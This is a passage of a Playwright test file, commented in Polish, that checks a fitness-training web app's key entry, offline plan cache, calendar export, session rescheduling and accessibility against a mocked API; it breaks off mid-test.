// Test interfejsu: web/ serwowane lokalnie, API Apps Script podmienione atrapą (page.route).
const test = require('node:test'), assert = require('node:assert');
const http = require('http'), fs = require('fs'), path = require('path');
const { chromium } = require('playwright');

const WEB = path.join(__dirname, '..', 'web');
const TYPES = { '.html': 'text/html', '.css': 'text/css', '.js': 'text/javascript', '.json': 'application/json', '.png': 'image/png', '.svg': 'image/svg+xml', '.woff2': 'font/woff2', '.webp': 'image/webp', '.mp4': 'video/mp4' };
const SCREENS = path.join(__dirname, 'screens');   // zrzuty 390×844 do przejrzenia (poza repo, .gitignore)
const DATA = {
  cfg: { name: 'Robert', pain: false, simple: true, extra: 1 },
  plan: [
    { week: 1, day: 'T1', title: 'FBW A', date: '2026-10-06', order: 1, name: 'Wyciskanie sztangi na ławce płaskiej', prio: 'A', sets: 3, reps: '6', pct: null, kg: 50, rpe: 8, note: '', extra: null, drop: 0 },
    { week: 1, day: 'T1', title: 'FBW A', date: '2026-10-06', order: 2, name: 'Zarzut i podrzut', prio: 'A', sets: 2, reps: '1+1', pct: 0.7, kg: 70, rpe: '', note: '', extra: 0, drop: 0 }
  ],
  logs: [], sessions: []
};

let server, base, browser;
// atrapa sieci dla testów service workera: SRV.slow = opóźnienie każdego pliku (ms, „słaby zasięg”), SRV.ovr = podmieniona treść
// pliku (np. sw.js z inną VERSION = nowa publikacja), SRV.hits = pobrane ścieżki
const SRV = { slow: 0, ovr: {}, hits: [] };
test.before(async () => {
  server = http.createServer((req, res) => {
    const u = decodeURIComponent(req.url.split('?')[0]), p = path.join(WEB, u.replace(/\/$/, '/index.html'));
    SRV.hits.push(u);
    const send = (e, b) => { if (e) { res.writeHead(404); return res.end(); } res.writeHead(200, { 'Content-Type': TYPES[path.extname(p)] || 'text/plain' }); res.end(b); };
    const go = () => SRV.ovr[u] != null ? send(null, SRV.ovr[u]) : fs.readFile(p, send);
    SRV.slow ? setTimeout(go, SRV.slow) : go();
  }).listen(0);
  base = 'http://localhost:' + server.address().port + '/';
  browser = await chromium.launch();
});
test.after(async () => { await browser.close(); server.close(); });

async function page(calls, offline, opt = {}) {
  const ctx = await browser.newContext(Object.assign({ viewport: { width: 390, height: 844 }, colorScheme: opt.scheme || 'light', reducedMotion: opt.motion ? 'no-preference' : 'reduce' }, opt.ua ? { userAgent: opt.ua } : {}, opt.touch ? { hasTouch: true } : {}));
  const data = opt.data || DATA;
  await ctx.route('**/macros/**', async r => {
    if (offline) return r.abort();
    const b = JSON.parse(r.request().postData() || '{}'); calls.push(b);
    await r.fulfill({ status: 200, headers: { 'Access-Control-Allow-Origin': '*', 'Content-Type': 'application/json' },
      body: JSON.stringify(b.fn === 'getData' && opt.deny && opt.deny(b) ? { ok: false, error: 'Brak dostępu.' }
        : { ok: true, result: b.fn === 'getData' ? (typeof data === 'function' ? data(b) : data) : (opt.api && opt.api(b)) || { ok: true } }) });
  });
  // podpowiedzi przy pierwszym użyciu zasłaniają część karty: domyślnie obejrzane, opt.tips je włącza
  if (!opt.tips) await ctx.addInitScript(() => { try { ['kabc', 'k0123456789a', 'kABCDEF01234'].forEach(k => { localStorage.setItem('tip_' + k, '["seria","boj","wiecej","kamera","dzien","pomoc","stoper","latwiej","skupienie","odpowiedz"]'); localStorage.setItem('nw_' + k, '["*"]'); }); } catch (e) {} });
  // ekran powitalny przy wejściu z linku (?k=) zasłania aplikację: domyślnie obejrzany, opt.wel go włącza
  if (!opt.wel) await ctx.addInitScript(() => { try { ['kabc', 'k0123456789a', 'kABCDEF01234'].forEach(k => localStorage.setItem('wel_' + k, '1')); } catch (e) {} });
  // ekran „Dziś” (zakładka Trening, gdy na dziś nie ma nic do zrobienia) zależy od prawdziwej daty: domyślnie wyłączony, opt.home go włącza
  if (!opt.home) await ctx.addInitScript(() => { try { localStorage.setItem('dz_off', '1'); } catch (e) {} });
  if (!opt.ar) await ctx.addInitScript(() => { try { localStorage.setItem('ar_off', '1'); } catch (e) {} });   // samo odświeżanie: { ar: true }
  // animacja otwarcia zasłania ekran przez 3 s: domyślnie aplikacja „była na ekranie przed chwilą” (znacznik z roku 2100 działa też w testach z przestawionym zegarem),
  // opt.intro ją włącza (pokazuje się tylko z opt.motion)
  if (!opt.intro) await ctx.addInitScript(() => { try { localStorage.setItem('intro', '4102444800000'); } catch (e) {} });
  const p = await ctx.newPage(); p.errors = []; p.on('pageerror', e => p.errors.push(e.message));
  p.on('console', m => { if (/Content Security Policy/i.test(m.text())) p.errors.push(m.text()); });   // blokada obcych skryptów (CSP): każde naruszenie = błąd
  p.external = []; p.on('request', q => { if (!q.url().startsWith(base) && !/\/macros\//.test(q.url())) p.external.push(q.url()); });
  return { ctx, p };
}
// start Treningu (1.12): nowe komentarze trenera są jedną linią „Trener skomentował · n nowe”; dotknięcie rozwija kartę w miejscu
const notesOpen = async p => { const b = await p.$('#cn-open'); if (b) { await b.click(); await p.waitForSelector('.cnote .cn-l'); } };
// data dnia w strefie czasowej komputera (tak liczy aplikacja), RRRR-MM-DD (3.12): toISOString() daje datę UTC, która w Polsce
// między 0:00 a 1:00 (latem do 2:00) jest wczorajsza, więc testy z „dziś” padały u Damiana po północy, a w CI (UTC) nie
const isoLocal = d => { const z = n => String(n).padStart(2, '0'); return d.getFullYear() + '-' + z(d.getMonth() + 1) + '-' + z(d.getDate()); };
const dayRel = (n, from) => { const x = from ? new Date(from) : new Date(); x.setDate(x.getDate() + n); return isoLocal(x); };
// czeka, aż atrapa API dostanie co najmniej n wywołań funkcji fn (3.12): okno i komunikat pokazują się przed odpowiedzią serwera,
// a pod obciążeniem (CI, kilka przebiegów naraz) zapytanie dochodzi do atrapy później; stały waitForTimeout tego nie gwarantuje
const callsOf = async (calls, fn, n = 1, ms = 5000) => {
  for (const t0 = Date.now(); ;) {
    const c = calls.filter(x => x.fn === fn); if (c.length >= n) return c.map(x => x.args[0]);
    if (Date.now() - t0 > ms) assert.fail(fn + ': ' + c.length + ' z ' + n + ' wywołań po ' + ms + ' ms');
    await new Promise(z => setTimeout(z, 20));
  }
};
// „Zakończ i zapisz”: przy niezapisanych seriach pierwsze dotknięcie tylko ostrzega (4.12, U20), drugie zapisuje
const endSess = async p => { await p.click('#saveSess'); if (await p.$('.s-warn')) await p.click('#saveSess'); };
// pole serii: wartość wpisana albo propozycja (placeholder z planu / poprzedniej serii)
const fval = (p, sel) => p.$eval(sel, i => i.value || i.dataset.ph || '');
// telefon chowa aplikację (inna aplikacja, blokada ekranu) albo pokazuje ją z powrotem: przeglądarka testowa sama tego nie robi,
// więc podmieniamy stan widoczności strony i wysyłamy to samo zdarzenie, które wysyła telefon
const setHidden = (p, hid) => p.evaluate(h => {
  Object.defineProperty(document, 'hidden', { configurable: true, get: () => h });
  Object.defineProperty(document, 'visibilityState', { configurable: true, get: () => h ? 'hidden' : 'visible' });
  document.dispatchEvent(new Event('visibilitychange'));
}, hid);
// kreator treningu w dwóch zakładkach (30.12): dotyka tak jak użytkownik, czyli najpierw zakładka, przy opcjach ćwiczenia jego „⋯”
const owGo = async (p, k) => { if (await p.getAttribute('#ow-t-' + k, 'aria-selected') !== 'true') await p.click('#ow-t-' + k); };
const owOpen = async (p, i) => { await owGo(p, 'list'); const b = `#ow-list [data-op="${i}"]`; if (await p.getAttribute(b, 'aria-expanded') !== 'true') await p.click(b); };
const owClick = async (p, sel) => { await owGo(p, 'list'); const m = /data-(?:tm|lk|em|link|join|circ|split|unlink|mv|ren-go)="(\d+)"/.exec(sel); if (m && !/data-g\]/.test(sel.replace(':not([data-g])', ''))) await owOpen(p, m[1]); await p.click(sel); };
const owFill = async (p, sel, v) => { await owGo(p, /ow-list/.test(sel) ? 'list' : 'add'); await p.fill(sel, v); await p.dispatchEvent(sel, 'input'); };
const PRO = Object.assign({}, DATA, { cfg: Object.assign({}, DATA.cfg, { simple: false }) });

test('bez klucza (iOS z ekranu głównego): wklejenie linku od trenera → klucz zapamiętany, plan wczytany', async () => {
  const calls = [];
  const { ctx, p } = await page(calls);
  await p.goto(base); await p.waitForSelector('#key-in');
  assert.match(await p.textContent('#main'), /Link od trenera lub kod/);
  assert.equal(calls.length, 0);                                  // bez klucza nic nie idzie do API
  await p.fill('#key-in', 'zły tekst'); await p.click('#key-go');
  assert.match(await p.textContent('#key-err'), /Nie rozpoznaję/);
  await p.fill('#key-in', '  https://trener.example/trening/?k=k0123456789a  ');
  await p.click('#key-go'); await p.waitForSelector('.set[data-o="1"]');
  assert.equal(await p.evaluate(() => localStorage.getItem('key')), 'k0123456789a');
  assert.equal(calls.find(c => c.fn === 'getData').key, 'k0123456789a');
  assert.equal(await p.textContent('#title'), 'FBW A');
  assert.doesNotMatch(p.url(), /k0123456789a/);                   // klucz zapamiętany i usunięty z paska adresu
  await p.goto(base + '?x=1&k=k0123456789a#plan'); await p.waitForSelector('.set[data-o="1"]');
  assert.equal(new URL(p.url()).search + new URL(p.url()).hash, '?x=1#plan');   // inne parametry i # zostają
  await p.goto(base); await p.waitForSelector('.set[data-o="1"]');      // kolejne uruchomienie bez ?k=
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('bez klucza: zły klucz wraca do wklejania z komunikatem; nowy klient bez planu wchodzi i ma „+ Własny trening”', async () => {
  const calls = [];
  const empty = Object.assign({}, DATA, { plan: [], logs: [], sessions: [] });
  const { ctx, p } = await page(calls, false, { data: empty, deny: b => b.key !== 'k0123456789a' });
  await p.goto(base); await p.waitForSelector('#key-in');
  await p.fill('#key-in', 'https://trener.example/trening/?k=kfffffffffff'); await p.click('#key-go');
  await p.waitForFunction(() => /nie działa/.test(document.querySelector('#key-err') && document.querySelector('#key-err').textContent));
  assert.equal(await p.evaluate(() => localStorage.getItem('key')), null);   // zły klucz nie zostaje w pamięci
  await p.fill('#key-in', 'Twój link: https://trener.example/trening/?k=k0123456789a.'); await p.click('#key-go');
  await p.waitForSelector('#own-first');
  assert.match(await p.textContent('#main'), /Jeszcze nie masz planu/);
  assert.equal(calls.filter(c => c.fn === 'getData').pop().key, 'k0123456789a');
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('bez klucza: sam kod też działa', async () => {
  const calls = [];
  const { ctx, p } = await page(calls);
  await p.goto(base); await p.waitForSelector('#key-in');
  await p.fill('#key-in', 'kABCDEF01234'); await p.press('#key-in', 'Enter');
  await p.waitForSelector('.set[data-o="1"]');
  assert.equal(calls.find(c => c.fn === 'getData').key, 'kABCDEF01234');
  await ctx.close();
});

test('bez klucza: „Wklej skopiowany link” (pusty schowek = komunikat, wiadomość z komunikatora = wejście) i wklejenie w pole', async () => {
  const calls = [];
  const { ctx, p } = await page(calls);
  await ctx.grantPermissions(['clipboard-read', 'clipboard-write'], { origin: base.replace(/\/$/, '') });
  await p.goto(base); await p.waitForSelector('#key-paste');
  await p.evaluate(() => navigator.clipboard.writeText(''));
  await p.click('#key-paste');
  await p.waitForFunction(() => /Schowek jest pusty/.test(document.querySelector('#key-err').textContent));
  assert.equal(calls.length, 0);
  await p.fill('#key-in', ''); await p.click('#key-go');
  assert.match(await p.textContent('#key-err'), /Pole jest puste/);
  // tak kopiuje WhatsApp kilka wiadomości: data, nadawca, niewidoczne znaki kierunku pisma
  await p.evaluate(() => navigator.clipboard.writeText('\u200e[10:24, 4.12.2026] Trener: https://trener.example/trening/?k=k0123456789a\nTen sam link tam wklej'));
  await p.click('#key-paste'); await p.waitForSelector('.set[data-o="1"]');
  assert.equal(calls.find(c => c.fn === 'getData').key, 'k0123456789a');
  assert.equal(await p.evaluate(() => localStorage.getItem('key')), 'k0123456789a');
  await ctx.close();
  // przytrzymaj pole → Wklej: bez szukania przycisku
  const c2 = [], b = await page(c2);
  await b.p.goto(base); await b.p.waitForSelector('#key-in');
  await b.p.focus('#key-in');
  await b.p.evaluate(() => { const i = document.querySelector('#key-in'); i.value = 'https://trener.example/trening/?k=kABCDEF01234';
    i.dispatchEvent(new InputEvent('input', { inputType: 'insertFromPaste', bubbles: true })); });
  await b.p.waitForSelector('.set[data-o="1"]');
  assert.equal(c2.find(c => c.fn === 'getData').key, 'kABCDEF01234');
  assert.deepEqual([...p.errors, ...b.p.errors], []);
  await b.ctx.close();
});

test('z kluczem: plan, tryb prosty, kompleks 1+1 = 2, zapis serii przez API', async () => {
  const calls = [];
  const { ctx, p } = await page(calls);
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]');
  assert.equal(await p.title(), 'Siła z Ruchu – Robert');
  assert.equal(await p.getAttribute('meta[name="color-scheme"]', 'content'), 'light dark');   // bez przyciemniania przez system (Samsung)
  assert.equal(await p.textContent('#title'), 'FBW A');
  assert.match(await p.textContent('#eyebrow'), /Tydz\. 1 · T1 · wt 06\.10/);
  assert.equal(await fval(p, '.set[data-o="2"][data-s="1"] .reps'), '2');
  assert.ok(await p.$('[data-extra="1"]'));                      // limit z cfg.extra
  assert.equal(await p.$('[data-extra="2"]'), null);             // plan dod_serie = 0 blokuje
  assert.equal(await p.textContent('#st-sets'), '0/5');
  await p.click('.set[data-o="1"][data-s="1"] .ok'); await p.waitForTimeout(200);
  const ls = calls.find(c => c.fn === 'logSet');
  assert.equal(ls.key, 'kabc'); assert.equal(ls.args[0].set, 1);
  assert.equal(await p.textContent('#st-sets'), '1/5');
  assert.equal(await p.textContent('#st-ton'), '300');           // 50 kg × 6
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('Nagłówek: chowa się przy przewijaniu w dół, wraca przy przewijaniu w górę i po zmianie zakładki', async () => {
  const { ctx, p } = await page([]);
  await p.goto(base + '?k=k0123456789a'); await p.waitForSelector('.set[data-o="1"]');
  await p.evaluate(() => { document.querySelector('#main').style.minHeight = '3000px'; });
  const hid = () => p.evaluate(() => document.querySelector('header').classList.contains('hid'));
  const to = async (y, want) => { await p.evaluate(v => window.scrollTo(0, v), y); await p.waitForFunction(w => document.querySelector('header').classList.contains('hid') === w, want); };
  assert.equal(await hid(), false);
  await to(600, true);                                            // w dół → schowany
  await p.waitForTimeout(300);
  assert.ok(await p.evaluate(() => document.querySelector('header').getBoundingClientRect().bottom <= 0));
  await to(560, false);                                           // trochę w górę → wraca
  await to(900, true);
  await p.click('#nav [data-tab="plan"]');                        // zmiana zakładki przewija na górę
  await p.waitForFunction(() => !document.querySelector('header').classList.contains('hid'));
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('błąd serwera przy kopii w pamięci: „wczytuję…”, potem „błąd serwera”, nie „offline”', async () => {
  let fail = false;
  const { ctx, p } = await page([], false, { deny: () => fail });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]');
  fail = true;
  await p.goto(base); await p.waitForSelector('.set[data-o="1"]');
  await p.waitForFunction(() => /Błąd serwera · dane z \d\d:\d\d/.test(document.querySelector('#sync').textContent));
  assert.doesNotMatch(await p.textContent('#sync'), /Brak połączenia|Bez sieci/);
  await ctx.close();
});
test('offline: po wcześniejszym otwarciu plan z pamięci telefonu', async () => {
  const { ctx, p } = await page([]);
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]');
  await ctx.unroute('**/macros/**'); await ctx.route('**/macros/**', r => r.abort());
  await p.goto(base); await p.waitForSelector('.set[data-o="1"]');          // bez ?k= – klucz z pamięci
  await p.waitForFunction(() => /Brak połączenia · dane z \d\d:\d\d/.test(document.querySelector('#sync').textContent));   // najpierw „wczytuję…”, „offline” dopiero po nieudanym zapytaniu
  await ctx.close();
});

// plan z blokiem B2 (tygodnie 7–8, tydz. 8 lżejszy), tydz. 7 T1 zrobiona
const ROW = (week, day, date, order, kg) => ({ week, day, title: 'Siła ' + day, date, order, name: 'Przysiad ' + order, prio: 'A', sets: 4, reps: '5', pct: null, kg, rpe: 8, note: '', extra: null, drop: 0, block: 'B2', group: '', swaps: [] });
const PLANNED = Object.assign({}, PRO, {
  plan: [ROW(7, 'T1', '2026-10-05', 1, 100), ROW(7, 'T2', '2026-10-07', 1, 100), ROW(7, 'T2', '2026-10-07', 2, 80),
    ROW(8, 'T1', '2026-10-12', 1, 60), ROW(8, 'T2', '2026-10-14', 1, 60)],
  sessions: [{ id: 'robert|7|T1', tydzien: 7, jednostka: 'T1', samopoczucie: 4, czas_min: 60 }]
});

test('Plan: dolne menu, pasek tygodnia (taśma dni), tydzień bloku, lżejszy tydzień, przejście do treningu', async () => {
  const { ctx, p } = await page([], false, { data: PLANNED });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set');
  await p.click('#nav [data-tab="plan"]'); await p.waitForSelector('.unit');
  assert.equal(await p.getAttribute('#nav [data-tab="plan"]', 'aria-current'), 'page');
  // tydzień kalendarzowy bieżącej jednostki (8 T2, 14.10): nagłówek z numerem tygodnia bloku, nie z arkusza
  assert.match(await p.textContent('#plan .wk-t'), /Blok B2 · tydz\. bloku 2\s*12–18\.10/);
  assert.match(await p.textContent('#stats'), /tydzień lżejszy/);
  assert.ok(await p.$$eval('#plan .wk-d', d => d.length) > 7);                   // taśma dni: kilka tygodni
  await p.click('#plan [data-wkd="-1"]');                                         // ◀ przewija taśmę o tydzień, po zatrzymaniu lista bierze ten tydzień
  await p.waitForFunction(() => /tydz\. bloku 1/.test(document.querySelector('#plan .wk-t').textContent));   // tydzień tylko w pasku dni (kajet, 5.12)
  assert.ok(await p.$('#plan .wk-d[data-date="2026-10-05"] .wk-u.st-done'));
  assert.ok(await p.$('#plan .wk-d[data-date="2026-10-07"] .wk-u.st-late'));          // po terminie, bez sesji
  assert.ok(await p.$('#plan .wk-d[data-date="2026-10-06"].free'));
  assert.equal(await p.$$eval('.unit', s => s.map(x => x.className.trim()).join()), 'unit done,unit');
  assert.equal(await p.$('#u-7-T1 [data-mv]'), null);                       // zrobionej nie przesuwamy
  await p.click('#u-7-T2 [data-go]'); await p.waitForSelector('#main:not([hidden]) .set');
  assert.match(await p.textContent('#eyebrow'), /Blok B2 · tydz\. 1 · T2/);
  assert.equal(await p.textContent('#st-sets'), '0/8');
  // pasek na Treningu: dotknięcie dnia otwiera jednostkę
  await p.click('#main .wk-d[data-date="2026-10-05"]'); await p.waitForTimeout(100);
  assert.match(await p.textContent('#eyebrow'), /T1 · pn 05\.10 · zrobiona/);
  // aplikacja zamknięta w tle i otwarta ponownie: ten sam dzień = ostatnio otwarta jednostka, nie dzisiejsza
  await p.reload(); await p.waitForSelector('#main:not([hidden]) .set');
  assert.match(await p.textContent('#eyebrow'), /T1 · pn 05\.10 · zrobiona/);
  const cu = JSON.parse(await p.evaluate(() => localStorage.getItem('cu_kabc')));
  assert.deepEqual([cu.w, cu.d], [7, 'T1']);
  // następnego dnia (po 6 h) znów dzisiejsza
  await p.evaluate(() => { const c = JSON.parse(localStorage.getItem('cu_kabc')); c.t = '2000-01-01'; c.at = 1; localStorage.setItem('cu_kabc', JSON.stringify(c)); });
  await p.reload(); await p.waitForSelector('#main:not([hidden]) .set');
  assert.doesNotMatch(await p.textContent('#eyebrow'), /T1 · pn 05\.10/);
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('Plan: „Dodaj do kalendarza” (link Google bez klucza, plik .ics z przypomnieniem, cały tydzień), tylko niezrobione od dziś', async () => {
  const { ctx, p } = await page([], false, { data: PLANNED });
  await p.clock.install({ time: new Date('2026-10-07T09:00:00') });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set');
  await p.click('#nav [data-tab="plan"]'); await p.waitForSelector('#u-7-T2');
  assert.equal(await p.$('#u-7-T1 [data-cal]'), null);                       // zrobiona (i minęła): bez przycisku
  await p.click('#u-7-T2 [data-cal]'); await p.waitForSelector('#kal-g');
  assert.match(await p.textContent('#kal-sub'), /T2 · .* · śr 07\.10 · ok\. \d+ min/);
  assert.equal(await p.$('[data-kall]'), null);                              // jedyny niezrobiony w tym tygodniu: bez „Cały tydzień”
  await p.fill('#kal-t', '07:30'); await p.dispatchEvent('#kal-t', 'change');
  await p.click('#sheet [data-kal="30"]');
  await p.evaluate(() => { window.__open = []; window.open = url => { window.__open.push(url); }; });   // bez sieci do Google: tylko adres
  await p.click('#kal-g');
  const url = (await p.evaluate(() => window.__open))[0], u = new URL(url);
  assert.equal(u.host, 'calendar.google.com');
  assert.equal(u.searchParams.get('action'), 'TEMPLATE');
  assert.match(u.searchParams.get('dates'), /^20261007T073000\/20261007T\d{6}$/);
  assert.match(u.searchParams.get('text'), /^Trening · /);
  assert.match(u.searchParams.get('details'), /1\. .+ – \d+×/);
  assert.doesNotMatch(url + u.searchParams.get('details'), /kabc/);   // klucz klienta nie trafia do kalendarza
  assert.deepEqual(await p.evaluate(() => JSON.parse(localStorage.getItem('kal_kabc'))), { t: '07:30', a: 30 });
  // plik .ics: godzina i przypomnienie zapamiętane
  await p.click('#u-7-T2 [data-cal]'); await p.waitForSelector('#kal-i');
  assert.equal(await p.inputValue('#kal-t'), '07:30');
  const [dl] = await Promise.all([p.waitForEvent('download'), p.click('#kal-i')]);
  assert.equal(dl.suggestedFilename(), 'trening-2026-10-07.ics');
  const ics = fs.readFileSync(await dl.path(), 'utf8');
  assert.match(ics, /BEGIN:VEVENT\r\nUID:trening-7-T2@[^\r]+\r\n/);
  assert.match(ics, /DTSTART:20261007T073000\r\n/);
  assert.match(ics, /TRIGGER:-PT30M/);
  assert.doesNotMatch(ics, /kabc/);
  // Trening → „⋯”: cały tydzień (następny tydzień ma dwie niezrobione) = jeden plik z dwoma wydarzeniami, Google wyłączony
  await p.click('#plan [data-wkd="1"]'); await p.click('#u-8-T1 [data-cal]'); await p.waitForSelector('[data-kall="1"]');
  await p.click('[data-kall="1"]');
  assert.equal(await p.isDisabled('#kal-g'), true);
  const [dl2] = await Promise.all([p.waitForEvent('download'), p.click('#kal-i')]);
  const ics2 = fs.readFileSync(await dl2.path(), 'utf8');
  assert.equal((ics2.match(/BEGIN:VEVENT/g) || []).length, 2);
  assert.match(ics2, /DTSTART:20261012T073000[\s\S]*DTSTART:20261014T073000/);
  await p.click('#nav [data-tab="trening"]'); await p.click('#umore'); await p.waitForSelector('#u-cal');
  await p.click('#u-cal'); await p.waitForSelector('#kal-sub');
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('Plan: zmiana dnia jednostki (widoczne dni, komunikat), „przesuń też kolejne”, offline przez kolejkę', async () => {
  const calls = [];
  const { ctx, p } = await page(calls, false, { data: PLANNED, api: b => b.fn === 'przesunJednostke' ? { ok: true, moved: b.args[0], skipped: [] } : null });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set');
  await p.click('#nav [data-tab="plan"]'); await p.click('#plan [data-wkd="-1"]');
  await p.click('#u-7-T2 [data-mv]'); await p.waitForSelector('#sheet .mv-d');
  assert.equal(await p.$$eval('#sheet .mv-d', b => b.length), 21);
  await p.click('#sheet [data-to="2026-10-08"]'); await p.waitForSelector('[data-shift]');
  assert.deepEqual(calls.filter(c => c.fn === 'przesunJednostke').map(c => c.args[0]), [[{ week: 7, day: 'T2', date: '2026-10-08' }]]);
  await p.waitForTimeout(100);
  assert.match(await p.textContent('#toast'), /T2: nowy dzień cz 08\.10 ✓/);
  assert.match(await p.textContent('[data-shift]'), /\+1 dzień/);
  // przytrzymanie dnia w pasku = zmiana dnia; zrobionej nie przesuwamy (komunikat zamiast martwego przycisku)
  await p.dispatchEvent('#plan .wk-d[data-date="2026-10-05"]', 'pointerdown'); await p.waitForTimeout(700);
  assert.match(await p.textContent('#toast'), /zrobiony/);
  // bez sieci: kolejne jednostki przesunięte lokalnie i w kolejce
  await ctx.unroute('**/macros/**'); await ctx.route('**/macros/**', r => r.abort());
  await p.click('[data-shift]'); await p.waitForTimeout(200);
  const q = await p.evaluate(() => JSON.parse(localStorage.getItem('q_kabc')));
  assert.deepEqual(q.map(x => x.fn + ':' + x.payload.map(m => m.week + m.day + '→' + m.date).join(',')),
    ['przesunJednostke:8T1→2026-10-13,8T2→2026-10-15']);
  // po ponownym otwarciu (dane z pamięci + kolejka) nowe daty zostają
  await p.goto(base); await p.waitForSelector('.set');
  await p.click('#nav [data-tab="plan"]');
  assert.deepEqual(await p.$$eval('.unit .dd b', b => b.map(x => x.textContent)), ['13', '15']);
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

// Pomost: tokeny jasny/ciemny, czcionki lokalne, etykiety ≥ 12 px, cele dotyku ≥ 44 px; zrzuty do tests/screens/
// tło ekranu Trening = kartka zeszytu (kajet, 5.12): jasny --paper, ciemny --board
const BG = { light: 'rgb(243, 241, 232)', dark: 'rgb(37, 51, 43)' };
const a11y = p => p.evaluate(() => {
  const out = [], vis = e => { const r = e.getBoundingClientRect(); return r.width > 0 && r.height > 0 && getComputedStyle(e).visibility !== 'hidden' && !e.closest('[hidden]'); };
  for (const e of document.querySelectorAll('body *')) {
    if (!vis(e) || e.classList.contains('sr') || ![...e.childNodes].some(n => n.nodeType === 3 && n.textContent.trim())) continue;
    const fs = parseFloat(getComputedStyle(e).fontSize);
    if (fs > 0 && fs < 12) out.push('etykieta ' + fs + 'px: ' + e.textContent.trim().slice(0, 20));   // 0 = tekst schowany (np. ✓ w kwadracie kajetu), jak w tests/a11y.js
  }
  for (const e of document.querySelectorAll('button, select, input:not([type=file]), textarea, label.btn, summary')) {
    if (!vis(e)) continue;
    const r = e.getBoundingClientRect();
    if (r.height < 44 - 0.5 || (e.tagName === 'BUTTON' && r.width < 44 - 0.5)) out.push('cel ' + Math.round(r.width) + '×' + Math.round(r.height) + ': ' + (e.className || e.tagName) + ' ' + (e.textContent || '').trim().slice(0, 15));
  }
  if (document.documentElement.scrollWidth > innerWidth) out.push('poziome przewijanie');
  return out;
});
for (const scheme of ['light', 'dark']) for (const [mode, data] of [['PROSTY', DATA], ['PRO', PLANNED]]) {
  test(`Pomost ${mode} ${scheme}: kolory, czcionki, rozmiary, zrzut`, async () => {
    const { ctx, p } = await page([], false, { scheme, data });
    await p.goto(base + '?k=kabc'); await p.waitForSelector('.set');
    await p.click('[data-warm="1"]');                                           // wiersz z ✕ też musi mieć cel 44 px
    // stany do zrzutu: S1 ✓, S2 ✕, S3 drop
    await p.click('.set[data-o="1"][data-s="1"] .ok'); await p.click('.set[data-o="1"][data-s="2"] .ok'); await p.click('.set[data-o="1"][data-s="2"] .ok');
    if (mode === 'PRO') await p.click('.set[data-o="1"][data-s="3"] .nt');      // PROSTY: numer serii bez przełączania typu
    await p.evaluate(() => document.fonts.ready);
    assert.equal(await p.evaluate(() => getComputedStyle(document.body).backgroundColor), BG[scheme]);
    assert.ok(await p.evaluate(() => document.fonts.check('700 20px "Big Shoulders Display"') && document.fonts.check('16px "Instrument Sans"')
      && [...document.fonts].some(f => f.family.includes('Big Shoulders') && f.status === 'loaded')), 'czcionki z web/fonts');
    assert.deepEqual(await a11y(p), []);
    fs.mkdirSync(SCREENS, { recursive: true });
    await p.evaluate(() => window.scrollTo(0, 0));
    await p.screenshot({ path: path.join(SCREENS, `${mode}-${scheme}.png`) });
    await p.screenshot({ path: path.join(SCREENS, `${mode}-${scheme}-cala.png`), fullPage: true });
    // ekran Plan
    await p.click('#nav [data-tab="plan"]'); await p.waitForSelector('.unit');
    await p.click('.unit details summary');
    assert.deepEqual(await a11y(p), [], 'Plan');
    await p.screenshot({ path: path.join(SCREENS, `${mode}-${scheme}-plan.png`) });
    assert.deepEqual(p.external, [], 'bez zapytań do zewnętrznych serwerów (Google Fonts itp.)');
    assert.deepEqual(p.errors, []);
    await ctx.close();
  });
}

// --- PR 4: serie ✓/✕, typ pod numerem, RPE/RIR, „Ostatnio”, kolor talerza ---
const lastSet = calls => calls.filter(c => c.fn === 'logSet').map(c => c.args[0]).pop();
/** wysiłek serii światłem: „oceń” → światło (L/S/W/X) albo dokładne RPE (v); wybór od razu zapisuje serię */
const light = async (p, row, q, v) => { await p.click(row + ' .ef'); await p.click(v !== undefined ? `.efp [data-v="${v}"]` : `.efp [data-q="${q}"]`); await p.waitForTimeout(100); };
const SERIES = Object.assign({}, PRO, {
  cfg: Object.assign({}, PRO.cfg, { scale: 'RIR' }),
  plan: [{ week: 2, day: 'T1', title: 'FBW A', date: '2026-10-13', order: 1, name: 'Przysiad', prio: 'A', sets: 3, reps: '5', pct: 0.7, kg: 70, rpe: 8, note: '', extra: 0, drop: 0, block: '', group: '', swaps: [] }],
  logs: [1, 2].map(s => ({ id: `robert|1|T1|1|${s}`, zapisano: '2026-10-06T10:00:00.000Z', cwiczenie: 'Przysiad', tydzien: 1, jednostka: 'T1', seria: s, kg: s === 1 ? 65 : 67.5, powt: 5, rpe: s === 1 ? 7 : 8.5, wykonane: 'TAK', typ: '' }))
});

test('Światła przy skali RIR: podpisy „RIR ≥ 3 / 2 / 0–1”, przy RPE „zapas …” (23.11)', async () => {
  const { ctx, p } = await page([], false, { data: SERIES });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]');
  const hints = async () => { await p.click('.set[data-o="1"][data-s="1"] .ef'); const h = await p.$$eval('.efp [data-q] small', a => a.map(x => x.textContent)); await p.click('.set[data-o="1"][data-s="1"] .ef'); return h; };
  const r = await hints();
  assert.match(r[0], /^RIR ≥ 3 · /); assert.match(r[1], /^RIR 2 · /); assert.match(r[2], /^RIR 0–1 · /); assert.equal(r[3], 'Seria nie wyszła');
  await p.click('[data-sc="RPE"]'); await p.waitForSelector('.set[data-o="1"]');
  assert.match((await hints())[0], /zapas ≥ 3/);
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('Serie: ✓ → ✕ (FAIL) → puste, poprawka zapisanej serii zapisuje od razu', async () => {
  const calls = [];
  const { ctx, p } = await page(calls, false, { data: PRO });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]');
  const row = '.set[data-o="1"][data-s="1"]';
  await p.click(row + ' .ok'); await p.waitForTimeout(100);
